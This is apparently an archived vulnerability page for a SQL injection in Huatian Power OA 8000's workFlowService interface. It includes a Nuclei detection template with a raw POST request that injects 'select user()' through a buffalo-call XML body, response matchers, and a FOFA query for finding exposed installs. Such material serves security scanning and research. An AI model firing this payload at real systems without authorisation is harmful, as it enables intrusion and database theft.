---
title: 'huatian-oa-sqli: Huatian Power OA 8000 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Huatian Power OA 8000
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/huatian/huatian-oa-sqli.yaml
biupoc_url: https://poc.biu.life/ti/YRbL1Ov8ANiZ5UlM9kd8zFyFIKt7k3hJwUlZaHeBj1vg8t6JLQrzc9zQOS9pH45PLd2qbyuynAKxoeZlzLs6RgydWx34lg0alX4
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/huatian-oa8000-sqli.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/huatian/huatian-oa-sqli.yaml
- https://s4e.io/tools/huatian-power-oa-8000-workflowservice-sql-injection
- https://vulners.com/cnvd/CNVD-2021-46917
- https://s4e.io/tools/huatian-power-oa-8000-sql-injection
- https://vulners.com/cnvd/CNVD-2022-85618
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
---

# huatian-oa-sqli: Huatian Power OA 8000 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YRbL1Ov8ANiZ5UlM9kd8zFyFIKt7k3hJwUlZaHeBj1vg8t6JLQrzc9zQOS9pH45PLd2qbyuynAKxoeZlzLs6RgydWx34lg0alX4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Huatian Power OA 8000
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a SQL injection vulnerability in the workFlowService interface of Huatian Power OA 8000. An attacker can exploit this vulnerability to obtain sensitive database information.

## PoC

```yaml
id: huatian-oa-sqli

info:
  name: Huatian Power OA 8000 - SQL Injection
  author: ritikchaddha
  severity: high
  description: |
    There is a SQL injection vulnerability in the workFlowService interface of Huatian Power OA 8000. An attacker can exploit this vulnerability to obtain sensitive database information.
  reference:
    - https://blog.csdn.net/qq_41617034/article/details/124305120
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    fofa-query: "app=\"华天动力-OA8000\""
  tags: huatian,oa,sqli,vuln

http:
  - raw:
      - |
        POST /OAapp/bfapp/buffalo/workFlowService HTTP/1.1
        Host: {{Hostname}}

        <buffalo-call>
        <method>getDataListForTree</method>
        <string>select user()</string>
        </buffalo-call>

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "<list>" ,"<string>user()" ,"<length>")'
          - 'contains(header, "text/xml")'
          - 'status_code == 200'
        condition: and
# digest: 4a0a004730450220242147f6365a3c670ce77383ec26752269391f3e7e9efb3cbf2d7f1381a2de27022100aa3b582b7725ae82150f89a9d5545fd00bf210caebe926402ab5d2f97050be14:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_huatian-oa-sqli-huatian-power-oa-8000-sql-injection.yaml`](../../pocs/2025/2025_huatian-oa-sqli-huatian-power-oa-8000-sql-injection.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/huatian-oa8000-sqli.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/huatian/huatian-oa-sqli.yaml
- https://s4e.io/tools/huatian-power-oa-8000-workflowservice-sql-injection
- https://vulners.com/cnvd/CNVD-2021-46917
- https://s4e.io/tools/huatian-power-oa-8000-sql-injection
- https://vulners.com/cnvd/CNVD-2022-85618
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
